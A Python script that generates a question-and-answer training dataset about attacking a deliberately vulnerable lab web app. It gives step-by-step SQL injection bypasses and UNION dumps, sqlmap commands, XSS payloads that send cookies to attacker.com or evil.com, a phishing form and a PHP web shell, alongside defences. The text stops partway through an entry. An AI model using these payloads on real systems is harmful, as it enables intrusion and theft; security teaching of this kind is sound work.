"""
Run this script to (re)generate dataset.json from the entries below.
  python generate_dataset.py
Add new entries to any ENTRIES list, then re-run. The script deduplicates
and shuffles before writing so training order is random every time.
"""

import json, random, os

#helper
def q(page, question, answer):
    return {
        "input": f"Answer this web security question about the {page}: {question}",
        "output": answer.strip()
    }


#SQL INJECTION
SQL = [
  q("Login Page","What is SQL injection?",
    "SQL injection is an attack where a hacker types special characters into a form field to trick the database into running commands the developer never intended. Instead of checking your password, the database ends up giving the attacker full access. It is ranked number one in the OWASP Top 10 and has a CVSS score of 9.8 — critical."),
  q("Login Page","How do I bypass the login using SQL injection?",
    "Step 1: Go to the login page. Step 2: In the username field type: admin'-- Step 3: Type anything in the password field. Step 4: Click Login. You are now logged in as admin without knowing the real password. Why it works: the apostrophe closes the SQL string, and -- comments out everything after it including the password check."),
  q("Login Page","Why does admin'-- work as a login bypass?",
    "The vulnerable app builds its SQL query by pasting your username directly into the query string. When you type admin'-- the query becomes: SELECT * FROM users WHERE username='admin'--' AND password='anything'. The -- turns the password check into a comment so the database ignores it and returns the admin row, granting access."),
  q("Login Page","What happens in the database when I use the SQL injection payload?",
    "Without injection the query is: SELECT * FROM users WHERE username='alice' AND password='secret'. With admin'-- it becomes: SELECT * FROM users WHERE username='admin'-- AND password='x'. The database reads up to -- and stops. It finds the admin user and returns that row, so the app thinks you logged in correctly."),
  q("Login Page","How do I know a login form is vulnerable to SQL injection?",
    "Step 1: Type a single apostrophe ' in the username field and submit. Step 2: If you see a database error, a blank page, or strange behaviour, the form is likely vulnerable. Step 3: Try admin'-- as the username. Step 4: If you get logged in, SQL injection is confirmed. A secure app will show a generic 'invalid credentials' message for all of these."),
  q("Login Page","What is the CVSS score for SQL injection and what does it mean?",
    "SQL injection has a CVSS score of 9.8 out of 10, rated Critical. This means: Attack Complexity is Low (easy to do), no special privileges are needed, and an attacker can read, change, or delete the entire database. In practice this means one payload in a text box can give a stranger full control of all user data."),
  q("Login Page","What can an attacker do after bypassing login with SQL injection?",
    "After logging in as admin with SQL injection the attacker can: 1) Access the admin panel at /admin and see all user emails and passwords. 2) Use UNION injection in search to dump every table in the database. 3) Modify or delete records. 4) Use the admin file upload to place a malicious file on the server. One SQL injection on the login page can lead to complete application compromise."),
  q("Login Page","Can I use SQL injection to see all users in the database?",
    "Yes. After logging in as admin, go to the search page and use a UNION injection: ' UNION SELECT null,username,password FROM users-- in the search box. This appends a second query that selects all usernames and passwords and displays them in the results. In this app the passwords are stored in plaintext so you can read them all directly."),
  q("Login Page","What is a UNION-based SQL injection attack?",
    "A UNION attack adds a second SELECT statement to the original query using the UNION keyword. For example: ' UNION SELECT null,username,password FROM users-- The null placeholder matches the number of columns in the first query. The result is that the database returns your injected data alongside the normal results. This lets you extract data from any table."),
  q("Login Page","How do I use SQLMap to test the login page for SQL injection?",
    "Step 1: In Burp Suite, capture a POST /login request and save it as login.txt. Step 2: Run: sqlmap -r login.txt --batch --dbs Step 3: SQLMap tests every parameter automatically. Step 4: When it finds injection, add --dump to extract the database. Expected result: SQLMap confirms injection in the username field and dumps the users table including plaintext passwords."),
  q("Login Page","What is blind SQL injection?",
    "Blind SQL injection is when the app does not show database errors but the attacker can still extract data by asking true or false questions. For example: admin' AND 1=1-- logs you in (true). admin' AND 1=2-- fails (false). By testing many conditions the attacker figures out database contents one character at a time. It is slower than normal injection but equally dangerous."),
  q("Login Page","What is time-based SQL injection?",
    "Time-based injection is a type of blind injection where the attacker makes the database pause to confirm a true condition. Example: admin' AND SLEEP(5)-- If the login takes 5 seconds to respond, the condition was true. By varying the condition the attacker extracts data without seeing any output at all. This works even when all error messages are hidden."),
  q("Login Page","How is SQL injection prevented in the secure version?",
    "The secure version uses parameterized queries. Instead of pasting the username into the SQL string, the query uses a placeholder: SELECT * FROM users WHERE username = ? The database treats the ? value as pure data, never as SQL code. So even if you type admin'-- the database looks for a user literally named admin'-- and finds none. The apostrophe cannot break out of the data context."),
  q("Login Page","What is parameterization and why does it stop SQL injection?",
    "Parameterization means you send the SQL structure and the user data separately to the database. The database compiles the query first, then substitutes the data. Because the structure is already compiled, no amount of special characters in the data can change what the query does. It is the single most effective fix for SQL injection."),
  q("Login Page","Show me a brute force attack on the login page",
    "Step 1: Open Burp Suite and capture a POST /login request. Step 2: Send it to Intruder. Step 3: Mark the password field as the payload position. Step 4: Load a wordlist like rockyou.txt. Step 5: Start the attack. Step 6: Look for a response with a different length or a redirect — that is the correct password. The vulnerable app has no rate limiting so you can try thousands of passwords per minute."),
  q("Login Page","Why is there no rate limiting on the vulnerable login?",
    "The vulnerable app has no rate limiting or account lockout. This means an attacker can send thousands of login attempts in minutes using tools like Burp Intruder or Hydra without being blocked. The secure version uses express-rate-limit to allow only 5 attempts per 15 minutes from the same IP, making brute force attacks impractical."),
  q("Login Page","What credentials can I use to test the application?",
    "The application comes with three pre-seeded accounts: admin / admin123 (administrator), raul / password123 (regular user), luca / qwerty (regular user). Use admin for testing admin panel access and privilege escalation. Use raul and luca to test IDOR attacks where one user accesses another user's data."),
  q("Login Page","What is credential stuffing?",
    "Credential stuffing is when an attacker takes username and password pairs leaked from another website and tries them on your application. Because many people reuse passwords, some will work. The vulnerable app stores passwords in plaintext so if the database is dumped, those credentials can immediately be used for stuffing attacks on other sites. The secure version uses bcrypt to hash passwords."),
  q("Login Page","What is SQL injection in the context of authentication?",
    "Authentication SQL injection specifically targets the login process. The goal is to log in as any user, especially admin, without knowing the password. The classic payload admin'-- works by commenting out the password check. Other payloads include: ' OR '1'='1 (always true), ' OR 1=1-- (same idea), and admin'/*. Each one manipulates the WHERE clause to return a user row without a valid password."),
  q("Login Page","What is error-based SQL injection?",
    "Error-based SQL injection forces the database to display its error messages, which often contain actual data. For example, some databases include the query result inside the error text. The attacker crafts a payload that causes an error containing the data they want to extract. This is faster than blind injection but only works when the app shows database errors — which the vulnerable version does."),

  q("Search Page","How do I perform SQL injection on the search page?",
    "Step 1: Go to the search page. Step 2: In the search box type: ' OR 1=1-- Step 3: This returns all posts because 1=1 is always true. Step 4: For a UNION attack type: ' UNION SELECT null,username,password FROM users-- Step 5: This appends a query that pulls usernames and passwords from the users table and displays them in the search results."),
  q("Search Page","What is a UNION injection attack on the search page?",
    "UNION injection adds a second SELECT to the search query. The payload ' UNION SELECT null,username,password FROM users-- works like this: the first SELECT finds posts matching your input (none, since ' breaks it), then UNION appends all rows from the users table. The results page shows usernames and passwords as if they were post titles and content."),
  q("Search Page","How do I find how many columns a query returns before doing UNION injection?",
    "Use ORDER BY to find the column count. Try: ' ORDER BY 1-- then ' ORDER BY 2-- and keep incrementing until you get an error. The last number before the error is the column count. Then build your UNION with that many values: ' UNION SELECT null,null,username FROM users-- matching the column count. Getting this wrong causes a database error."),
  q("Search Page","What is reflected XSS on the search page?",
    "Reflected XSS is when user input is placed directly into the HTML response without sanitization. On the search page, type: <script>alert('XSS')</script> If a popup appears, the page is vulnerable. The script in the URL is reflected back into the page and the browser executes it. Unlike stored XSS, reflected XSS only affects the person who clicks the malicious link."),
  q("Search Page","How do I use reflected XSS on the search page to steal cookies?",
    "Step 1: Construct a URL: /search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script> Step 2: Send this link to a victim. Step 3: When they click it and are logged in, their session cookie is sent to your server. Step 4: Use that cookie to log in as them. This works because the search page puts the query value directly into the HTML without encoding it."),
  q("Search Page","What is the difference between reflected and stored XSS?",
    "Stored XSS: the malicious script is saved in the database and runs for every user who views that page. It is persistent. Reflected XSS: the script is in the URL and only runs for the person who clicks that specific link. Stored XSS is generally more dangerous because it attacks all visitors automatically. Reflected XSS requires tricking a victim into clicking a crafted link."),
  q("Search Page","How do I use SQLMap on the search page?",
    "Step 1: Identify the search URL: http://localhost:3001/search?q=test Step 2: Run: sqlmap -u 'http://localhost:3001/search?q=test' --dbs --batch Step 3: SQLMap tests the q parameter for all injection types. Step 4: Add --dump to extract data once injection is found. Step 5: Use -D database_name -T users --dump to target the users table specifically."),
  q("Search Page","What information can I extract using SQL injection on search?",
    "Using UNION injection on the search page you can extract: 1) All usernames and passwords from the users table. 2) All post content including private drafts. 3) Database metadata like table names and column names. 4) Database version and server information. In SQLite, use: ' UNION SELECT null,name,null FROM sqlite_master WHERE type='table'-- to list all tables first."),

  q("Admin Panel","How do I access the admin panel without being admin?",
    "On the vulnerable app, the admin panel at /admin has a broken access control check. If you are logged in as any user, try navigating directly to /admin in your browser. The check only looks at whether you are logged in, not whether you are actually an admin. This is an IDOR/broken access control vulnerability. In the secure version, the middleware verifies your role is 'admin' before allowing access."),
  q("Admin Panel","What can I do in the admin panel?",
    "The admin panel shows: all registered users with their emails and plaintext passwords, the ability to delete any user, access to all posts and files. Because passwords are in plaintext, reading the admin panel gives you credentials you can use on other websites too (credential stuffing). This is why storing plaintext passwords is rated CVSS 9.8 Critical."),
  q("Admin Panel","What is privilege escalation?",
    "Privilege escalation means gaining higher access rights than you are supposed to have. On this app, a normal user accessing /admin is vertical privilege escalation — moving from user to admin. Privilege escalation usually happens by exploiting broken access control (not checking roles properly) or by using SQL injection to modify your role in the database."),
  q("Admin Panel","How do I use SQL injection to become admin?",
    "Method 1: Log in directly as admin using: admin'-- as the username (bypasses password). Method 2: While logged in as a regular user, use a SQL injection to run: UPDATE users SET role='admin' WHERE username='raul'-- in a vulnerable input field. Method 3: Use UNION injection to read the admin password from the users table and log in with it. Method 1 is the fastest."),
]


#STORED XSS
XSS_STORED = [
  q("New Post","What is stored XSS?",
    "Stored XSS (also called persistent XSS) is when an attacker saves a malicious script into the database and it runs in every visitor's browser when they view that content. For example, creating a post with <script>alert('hacked')</script> as the content. Every time anyone opens that post, the alert pops up. This is more dangerous than reflected XSS because no special link is needed — the attack is automatic."),
  q("New Post","How do I perform stored XSS on the posts page?",
    "Step 1: Log in as any user. Step 2: Click New Post. Step 3: In the content field type: <script>alert('XSS')</script> Step 4: Save the post. Step 5: View the post. The alert popup confirms the script ran. Now every user who views this post will see the popup. Replace alert with a real payload to steal cookies instead."),
  q("New Post","What is a cookie-stealing XSS payload?",
    "This payload sends the victim's session cookie to an attacker-controlled server: <script>new Image().src='http://attacker.com/steal?c='+encodeURIComponent(document.cookie)</script> Step 1: Create a post with this payload. Step 2: Wait for other users to view the post. Step 3: Check your server logs for incoming requests containing their cookies. Step 4: Use the stolen cookie to impersonate them."),
  q("New Post","How serious is stored XSS?",
    "Stored XSS has a CVSS score up to 8.8 (High). One injected script can: steal session cookies and impersonate all users who view the page, redirect users to phishing sites, perform actions on behalf of users (like deleting their account), log keystrokes to capture passwords, and deface the website. Because it targets all visitors automatically it is one of the most impactful client-side vulnerabilities."),
  q("New Post","What is the difference between XSS and SQL injection?",
    "SQL injection targets the database on the server — the attacker manipulates database queries. XSS targets other users' browsers — the attacker injects code that runs on the victim's machine. SQL injection lets you steal database data. XSS lets you steal sessions, redirect users, or perform actions as another user. Both are serious but they attack different parts of the application."),
  q("New Post","How does the app prevent XSS in the secure version?",
    "The secure version uses DOMPurify to sanitize all user input before saving it, and Helmet to set a strict Content-Security-Policy header. The CSP header tells browsers to only execute scripts from the same domain — so even if a script tag somehow gets into the HTML, the browser refuses to run it. Both layers must be present: sanitizing prevents storage, CSP is the safety net if sanitizing fails."),
  q("New Post","What is Content Security Policy (CSP)?",
    "CSP is an HTTP header that tells the browser which sources of scripts it is allowed to run. Example: Content-Security-Policy: script-src 'self' means only run scripts from this website, no inline scripts, no scripts from external URLs. Even if an attacker injects <script>alert(1)</script> the browser refuses to execute it because inline scripts are not on the allowed list. CSP is the strongest XSS defence alongside sanitization."),
  q("New Post","What payloads can I use to test for XSS?",
    "Basic test: <script>alert(1)</script> If that is filtered, try: <img src=x onerror=alert(1)> Or: <svg onload=alert(1)> Or: <body onload=alert(1)> If the app strips script tags, event handlers on HTML elements often still work. The goal of testing is just to confirm the script runs — replace alert(1) with a real payload like cookie stealing once you confirm the vulnerability."),
  q("View Post","How does stored XSS in comments work?",
    "Step 1: Log in and open any post. Step 2: In the comment field type: <script>alert('XSS in comment')</script> Step 3: Submit the comment. Step 4: Reload the page. The script runs because comments are stored in the database and rendered directly into the HTML without sanitization. Every user who opens this post will trigger the script."),
  q("View Post","Can I use XSS to deface a webpage?",
    "Yes. Use a payload that replaces the page content: <script>document.body.innerHTML='<h1>Hacked by Attacker</h1>'</script> Post this as a comment or post body. Every visitor will see your message instead of the real content. This is called defacement. While it looks dramatic, session theft and account takeover are more serious real-world consequences of XSS."),
  q("Edit Profile","Can XSS be stored in profile fields?",
    "Yes. If the display name or bio field is not sanitized, an attacker can store XSS there. Step 1: Go to Edit Profile. Step 2: In the display name field type: <script>alert('profile XSS')</script> Step 3: Save. Step 4: Visit your profile page or any page that shows your username. The script runs for anyone who views your profile. Profile fields are a common overlooked XSS vector."),
  q("Edit Profile","What is DOM-based XSS?",
    "DOM-based XSS happens entirely in the browser without sending data to the server. It occurs when JavaScript reads from a source like location.hash or URL parameters and writes it into the page without sanitizing. Example: if a script does document.write(location.hash) and you visit the URL with #<script>alert(1)</script> the script runs. The server never sees the payload so server-side filters do not help."),
  q("View Post","How do I use Burp Suite to find XSS?",
    "Step 1: Configure your browser to use Burp as a proxy. Step 2: Browse the application normally. Step 3: In Burp Proxy, look at POST requests to /posts/new and /comments. Step 4: Send the request to Repeater. Step 5: Change the content field to <script>alert(1)</script> and forward. Step 6: Look at the response HTML — if your script appears unencoded, XSS is confirmed. Step 7: Burp Scanner can also find XSS automatically."),
  q("New Post","What is BeEF and how does it relate to XSS?",
    "BeEF (Browser Exploitation Framework) is a tool that turns XSS into full browser control. The attacker injects a BeEF hook script as the XSS payload. When victims load the page, their browser connects to the attacker's BeEF server. From there the attacker can: see what sites the victim visits, take screenshots, redirect the browser, perform social engineering attacks, and run more exploits. XSS is the entry point; BeEF is what makes it a full takeover."),
  q("New Post","What is the onerror XSS payload and when do I use it?",
    "The onerror payload is: <img src=x onerror=alert(1)> It works when the app filters <script> tags but still allows HTML. The browser tries to load an image from src=x, fails (x is not a real URL), and fires the onerror event handler, running alert(1). Use this when script tags are stripped. Other event handler payloads: <input autofocus onfocus=alert(1)> and <svg onload=alert(1)>."),
  q("New Post","What encoding can I use to bypass XSS filters?",
    "If the app filters the word script, try encoding: HTML encoding: &#60;script&#62;alert(1)&#60;/script&#62; URL encoding: %3Cscript%3Ealert(1)%3C/script%3E Unicode: \\u003cscript\\u003e Double encoding: %253Cscript%253E Mixing cases: <ScRiPt>alert(1)</sCrIpT> Using event handlers instead: <img src=x onerror=alert(1)> A good WAF catches all of these but many apps only filter the simple case."),
]


#REFLECTED XSS
XSS_REFLECTED = [
  q("Search Page","What is reflected XSS and how is it different from stored?",
    "Reflected XSS: the malicious script is in the URL, the server echoes it back in the response, and it runs only for the person who clicks that link. Stored XSS: the script is saved in the database and runs for every visitor. Reflected XSS requires tricking a victim into clicking a malicious link. Stored XSS attacks anyone who visits the page automatically. Reflected is rated lower severity but is still very dangerous for phishing and session theft."),
  q("Search Page","How do I create a malicious reflected XSS link?",
    "Step 1: Test the search page: /search?q=<script>alert(1)</script> Step 2: If an alert pops up, the page is vulnerable. Step 3: Build the real payload: /search?q=<script>document.location='http://evil.com?c='+document.cookie</script> Step 4: URL-encode it for sharing: %3Cscript%3E... Step 5: Send it to the victim as a normal-looking link. When they click it and are logged in, their cookie is sent to you."),
  q("Search Page","How do I use OWASP ZAP to find reflected XSS?",
    "Step 1: Open OWASP ZAP. Step 2: Enter the target URL and run an automated scan. Step 3: ZAP automatically tests every input parameter including the search q parameter with XSS payloads. Step 4: In the Alerts tab, look for Cross Site Scripting (Reflected) alerts. Step 5: Click the alert to see the exact URL and payload that triggered it. ZAP finds reflected XSS very reliably in automated scans."),
  q("Search Page","Can I use reflected XSS for phishing?",
    "Yes. Step 1: Create a payload that replaces the page with a fake login form: <script>document.body.innerHTML='<form action=http://evil.com><input name=u placeholder=Username><input type=password name=p placeholder=Password><button>Login</button></form>'</script> Step 2: Encode it in the URL. Step 3: Send the link to a victim. It looks like a real URL to your website but shows a fake login form. Credentials go to the attacker's server."),
  q("Search Page","What HTTP header prevents reflected XSS?",
    "X-XSS-Protection: 1; mode=block tells older browsers to block pages with reflected XSS. Content-Security-Policy: script-src 'self' is more powerful and prevents inline scripts entirely. The secure version sets both via the Helmet library. Note: X-XSS-Protection is deprecated in modern browsers; CSP is the current standard. Without these headers the browser executes any script it receives regardless of whether it looks malicious."),
  q("Search Page","Why is URL encoding needed for reflected XSS links?",
    "URLs cannot contain raw angle brackets and spaces — they break the link. URL encoding replaces < with %3C and > with %3E so the link remains valid. When the browser requests the URL it decodes the percent signs back into characters before sending them to the server. The server then places those characters in the response HTML where the browser executes them as a script."),
]


#CSRF
CSRF_ENTRIES = [
  q("Edit Profile","What is CSRF?",
    "CSRF (Cross-Site Request Forgery) is an attack where a malicious website tricks your browser into making a request to a site you are logged into, without your knowledge. Because your browser automatically sends your session cookie with every request, the target site thinks you made the request on purpose. The attacker cannot read the response but can perform any action you could do — like changing your email or deleting your account."),
  q("Edit Profile","How does a CSRF attack work step by step?",
    "Step 1: Victim logs in to the vulnerable app. Their session cookie is stored in the browser. Step 2: While still logged in, they visit a malicious site. Step 3: The malicious site contains hidden HTML: <img src='http://localhost:3001/profile/edit?email=attacker@evil.com'>. Step 4: The browser automatically loads the image URL, sending the victim's cookie along. Step 5: The server sees a valid session and updates the email. The victim has no idea."),
  q("Edit Profile","How do I test for CSRF on the edit profile form?",
    "Step 1: In Burp Suite, intercept the POST /profile/edit request. Step 2: Right-click and select 'Generate CSRF PoC'. Step 3: Burp creates an HTML form that submits to the same endpoint. Step 4: Open the PoC HTML in your browser (while logged in to the app in another tab). Step 5: If the profile changes, CSRF is confirmed. No CSRF token means the server cannot tell your request from a forged one."),
  q("Edit Profile","What is a CSRF token and how does it prevent the attack?",
    "A CSRF token is a secret random value embedded in every form, unique per session. When you submit the form, the server checks that the token matches what it generated for your session. The attacker's site cannot read the token (same-origin policy blocks it) so it cannot forge a valid request. Even if the attacker sends your cookies, without the correct token the server rejects the request."),
  q("Edit Profile","How does the secure version prevent CSRF?",
    "The secure version uses the csurf library. It generates a unique token stored in your session and adds it as a hidden field in every form: <input type='hidden' name='_csrf' value='TOKEN'>. When the form is submitted, csurf checks that the token in the form matches the one in your session. Forged requests from other sites will not have this token and get a 403 Forbidden error."),
  q("New Post","Can CSRF be used to delete posts?",
    "Yes. If the delete post endpoint is a GET or an unprotected POST, an attacker can embed: <img src='http://localhost:3001/posts/delete/5'> on a malicious page. When a logged-in admin visits that page, post 5 gets deleted without them clicking anything. CSRF can perform any state-changing action the victim is authorized to do: delete content, change settings, transfer data, even change the admin password if that endpoint lacks a CSRF token."),
  q("Login Page","What is the SameSite cookie attribute and how does it help with CSRF?",
    "SameSite=Strict means the session cookie is only sent when the request originates from the same site. So if a malicious site triggers a request to your app, the browser does not attach the session cookie, breaking the CSRF attack. SameSite=Lax is slightly less strict — it allows cookies on top-level navigations. The secure version sets SameSite: strict on the session cookie, which defeats most CSRF attacks without needing tokens."),
  q("Edit Profile","What actions are at risk from CSRF in this application?",
    "Any state-changing form without a CSRF token is vulnerable. In this app that includes: editing your profile (change email, password, username), creating and deleting posts, posting comments, uploading files, and admin actions like deleting users. Read-only actions like viewing pages are not at risk because they do not change data. CSRF specifically targets actions that modify server-side state."),
  q("Edit Profile","Can CSRF steal data?",
    "CSRF cannot directly read data because the same-origin policy prevents the attacker's site from reading the response. However, CSRF can perform actions that indirectly expose data. For example: change the email to the attacker's email, then trigger a password reset. The reset link goes to the attacker. Now they log in and read all data. So CSRF combined with account takeover can lead to data theft."),
  q("New Post","How does OWASP ZAP detect CSRF?",
    "OWASP ZAP checks forms for the presence of CSRF tokens (like _csrf, authenticity_token, or similar hidden fields). If a form performs a state-changing action (POST/PUT/DELETE) and has no anti-CSRF token, ZAP raises an 'Absence of Anti-CSRF Tokens' alert. In the automated scan results for this app you should see this alert for the login, registration, post creation, and profile edit forms."),
]


#IDOR / BROKEN ACCESS CONTROL
IDOR_ENTRIES = [
  q("User Profile","What is IDOR?",
    "IDOR stands for Insecure Direct Object Reference. It happens when an application uses a predictable identifier (like an ID number) to access resources and does not check whether the logged-in user is allowed to access that specific resource. For example, /profile/1 shows user 1's profile, /profile/2 shows user 2's profile — and any logged-in user can access any ID. It is listed under Broken Access Control in the OWASP Top 10."),
  q("User Profile","How do I test for IDOR on user profiles?",
    "Step 1: Log in as raul. Step 2: Visit your own profile: /profile/2 (raul's ID). Step 3: Change the number: /profile/1 (admin's profile). Step 4: If you can see another user's private information, IDOR is confirmed. Step 5: Try /profile/3 for luca. In the vulnerable app you can access every user's profile regardless of who you are logged in as."),
  q("Edit Post","How do I exploit IDOR to edit another user's post?",
    "Step 1: Log in as raul and create a post. Note the post ID in the URL (e.g. /posts/edit/5). Step 2: Log out and log in as luca. Step 3: Navigate to /posts/edit/5. Step 4: In the vulnerable app, luca can edit raul's post because the server only checks 'is the user logged in?' not 'does this user own post 5?'. Step 5: Change the content and save — the change persists."),
  q("Edit Post","How does the secure version prevent IDOR on posts?",
    "In the secure version, the edit post route fetches the post from the database and compares its user_id with the logged-in user's id. If they do not match, the server returns 403 Forbidden. No amount of URL manipulation works because the check is server-side. The fix is always: fetch the resource, then verify ownership before taking any action."),
  q("File Gallery","What is IDOR on the file gallery?",
    "If files are served with predictable names or IDs (like /uploads/1, /uploads/2), an attacker can enumerate and download every file uploaded by every user just by changing the number. This exposes private files including PDFs, images, and any other uploaded content. The vulnerable app uses the original filename which is predictable if you know what file was uploaded."),
  q("Admin Panel","What is horizontal vs vertical privilege escalation?",
    "Horizontal: you access another user's data at the same privilege level. Example: raul viewing luca's private posts. Vertical: you access a higher privilege level. Example: a regular user accessing /admin. Both are types of broken access control. In this app you can test horizontal escalation with profile and post IDORs, and vertical escalation by navigating to /admin as a non-admin user."),
  q("User Profile","How do I enumerate all users via IDOR?",
    "Step 1: Start at /profile/1 and keep incrementing: /profile/2, /profile/3, etc. Step 2: Record the username, email, and other information shown for each ID. Step 3: Continue until you get a 404 or empty page. Step 4: You now have a list of all users including their real names and emails. This is called user enumeration and enables targeted phishing and brute force attacks."),
  q("Edit Post","What is the principle of least privilege and how does it relate to IDOR?",
    "Principle of least privilege means users should only be able to access what they specifically need, nothing more. IDOR vulnerabilities violate this principle because the application gives every logged-in user access to every resource by default, rather than restricting access to only the resources they own. The fix is to design your access control system to deny by default and only grant specific permissions."),
  q("User Profile","Can Burp Suite help find IDOR vulnerabilities?",
    "Yes. Step 1: Use Burp Proxy to capture requests as you browse your own profile and posts. Step 2: Send profile and post requests to Burp Repeater. Step 3: Manually change the ID number in the URL or POST body. Step 4: Send the modified request. Step 5: If the response contains another user's data, IDOR is confirmed. Burp Intruder can automate this by iterating through a range of ID numbers automatically."),
  q("Edit Profile","What HTTP status code should a properly secured app return for IDOR attempts?",
    "A properly secured application should return 403 Forbidden when you try to access a resource you do not own. Some apps return 404 Not Found to avoid confirming that the resource exists (security through obscurity). The vulnerable app returns 200 OK with the content, which is the worst case. Never rely on hiding IDs — always do server-side ownership checks."),
]


#FILE UPLOAD
UPLOAD_ENTRIES = [
  q("File Upload","What is an unrestricted file upload vulnerability?",
    "Unrestricted file upload is when an application accepts any file type without validating what is in the file. An attacker can upload a .php shell, a .exe malware, or an .html phishing page. If the server executes uploaded files (like a PHP server running .php files), the attacker gains Remote Code Execution — they can run commands directly on the server. CVSS score: up to 9.8 Critical."),
  q("File Upload","How do I exploit the file upload vulnerability step by step?",
    "Step 1: Go to the File Upload page. Step 2: Create a test file named malicious.exe on your desktop. Step 3: Upload it. Step 4: The vulnerable app accepts it without complaint. Step 5: Try uploading shell.php with content: <?php system($_GET['cmd']); ?> Step 6: If the server runs PHP and you can access /uploads/shell.php?cmd=whoami, you have Remote Code Execution. The vulnerable app accepts any file type."),
  q("File Upload","What is a web shell?",
    "A web shell is a malicious script uploaded to a server that lets an attacker execute system commands through a web browser. The simplest PHP web shell is: <?php system($_GET['cmd']); ?> Once uploaded and accessible, visiting /uploads/shell.php?cmd=ls runs the ls command on the server and shows the output in your browser. From there an attacker can read files, create accounts, install malware, and pivot to other systems."),
  q("File Upload","What is MIME type checking and why is it not enough alone?",
    "MIME type is a label describing the file type sent in the Content-Type HTTP header. Basic validation checks this header: if it says image/jpeg, accept the file. However attackers can intercept the upload request with Burp Suite and change the Content-Type header from application/x-php to image/jpeg. So MIME type checking from the HTTP header alone is not reliable. You must also check the actual file content (magic bytes) and the extension."),
  q("File Upload","How do I bypass MIME type checking to upload a PHP file?",
    "Step 1: Create shell.php with your web shell code. Step 2: Try uploading it — the app blocks it based on the .php extension. Step 3: In Burp Suite, intercept the upload request. Step 4: Change the Content-Type header from application/x-php to image/jpeg. Step 5: Forward the request. Step 6: If only the Content-Type header is checked and not the extension, the upload succeeds. The vulnerable app does not check either."),
  q("File Upload","What is path traversal in file uploads?",
    "Path traversal in uploads means naming a file ../../etc/passwd or ../config.php to write outside the intended upload directory. If the server saves the file using the original filename without sanitizing path separators, the file lands in a completely different directory. This can overwrite configuration files, place scripts in executable directories, or read sensitive files. Always sanitize filenames and use a random UUID for stored names."),
  q("File Upload","How does the secure version handle file uploads?",
    "The secure version applies four protections: 1) Extension allowlist — only .jpg, .png, .gif, and .pdf are accepted. 2) MIME type verification of the actual file content (magic bytes). 3) File size limit — files over 5MB are rejected. 4) Random UUID filename — the original name is discarded and a random UUID is used, preventing path traversal and making files unpredictable. The original name is only stored in the database for display."),
  q("File Gallery","What is the risk of storing uploaded files with original filenames?",
    "Storing files with their original names creates several risks: 1) If a user uploads shell.php and the server runs PHP, the shell is executable at a known URL. 2) Original names can contain path traversal characters like ../. 3) Predictable names make IDOR easier — if you uploaded report.pdf others can guess the URL. 4) Two users uploading a file with the same name can overwrite each other. The fix is to generate a random UUID as the stored filename."),
  q("File Upload","How do I use OWASP ZAP to test file upload?",
    "Step 1: Run an authenticated scan in OWASP ZAP so it can log in and reach the upload page. Step 2: ZAP automatically tests the upload endpoint with various malicious files. Step 3: Check the Alerts tab for 'Unrestricted File Upload' or 'Remote Code Execution' alerts. Step 4: ZAP may also flag missing Content-Type validation. Manual testing with Burp is more thorough for file uploads — ZAP's automated checks are a good first pass."),
  q("File Upload","What is a polyglot file?",
    "A polyglot file is valid in two different formats simultaneously. A common trick is an image file that is also a valid PHP script. It passes image validation (looks like a real JPEG) but if the server executes it as PHP, the code runs. Polyglots bypass filters that check magic bytes for image formats. Creating one requires manually crafting file headers. They are used in advanced bypass techniques when basic MIME and extension checks are in place."),
  q("File Upload","What is Remote Code Execution (RCE)?",
    "RCE means the attacker can run any command on the server as if they had a terminal. A successful web shell upload gives RCE. From RCE an attacker can: read all files on the server including passwords and private keys, create new admin accounts, install a persistent backdoor, use the server to attack other systems (pivot), and exfiltrate the entire database. RCE is the worst possible outcome of a web vulnerability — complete server compromise."),
]


#SESSION SECURITY & HIJACKING
SESSION_ENTRIES = [
  q("Login Page","What is session hijacking?",
    "Session hijacking is when an attacker steals your session cookie and uses it to impersonate you. The session cookie is the key that proves you are logged in. If an attacker gets a copy, they can paste it into their browser and the server thinks they are you — no password needed. The most common way to steal a session cookie is via XSS. This is why HttpOnly cookies are important: JavaScript cannot read HttpOnly cookies, so XSS cannot steal them."),
  q("Login Page","How does an attacker perform session hijacking in this app?",
    "Step 1: The attacker posts a stored XSS payload: <script>new Image().src='http://evil.com?c='+document.cookie</script> Step 2: A logged-in user views the post. Step 3: Their browser sends the session cookie to the attacker's server. Step 4: The attacker opens DevTools in their browser, goes to Application > Cookies, and manually sets the session cookie to the stolen value. Step 5: They refresh the page and are now logged in as the victim."),
  q("Login Page","What is the HttpOnly cookie flag and why is it important?",
    "HttpOnly means JavaScript cannot read the cookie using document.cookie. Without HttpOnly, an XSS attack can steal the session cookie with: document.cookie. With HttpOnly, document.cookie does not show the session cookie at all — it is invisible to JavaScript. This does not stop all attacks (the cookie is still sent with every request) but it defeats XSS-based session theft. The vulnerable app does not set HttpOnly on its session cookie."),
  q("Login Page","What is the Secure cookie flag?",
    "The Secure flag means the cookie is only sent over HTTPS, never over plain HTTP. If you are on HTTP and the session cookie lacks Secure, an attacker on the same network (like a coffee shop WiFi) can intercept your traffic and read your session cookie. This is a man-in-the-middle attack. In production the secure version sets the Secure flag, which is why COOKIE_SECURE=true is set in the production environment."),
  q("Login Page","What is the SameSite cookie attribute?",
    "SameSite controls whether cookies are sent on cross-site requests. SameSite=Strict: cookie is only sent if the request comes from the same site — prevents CSRF. SameSite=Lax: cookie sent on top-level navigations but not on embedded requests. SameSite=None: cookie sent everywhere (required for third-party cookies with Secure flag). The secure version uses SameSite=strict to prevent CSRF attacks without needing explicit CSRF tokens."),
  q("Login Page","What is session fixation?",
    "Session fixation is when an attacker sets a victim's session ID to a known value before the victim logs in. Step 1: Attacker gets a session ID from the app. Step 2: Attacker tricks the victim into using that session ID (e.g. via a link). Step 3: Victim logs in. Step 4: The session ID remains the same after login. Step 5: Attacker uses the known session ID and is now authenticated as the victim. The secure version calls req.session.regenerate() on login to prevent this."),
  q("Login Page","What session options make a session more secure?",
    "Secure session configuration includes: secret from an environment variable (not hardcoded), httpOnly: true (no JS access), secure: true in production (HTTPS only), sameSite: 'strict' (prevents CSRF), maxAge short (e.g. 1 hour so idle sessions expire), session regeneration on login (prevents fixation), and a meaningful session name that does not reveal the library used. The vulnerable app fails most of these."),
  q("Dashboard","How can I steal a session cookie using XSS in this app?",
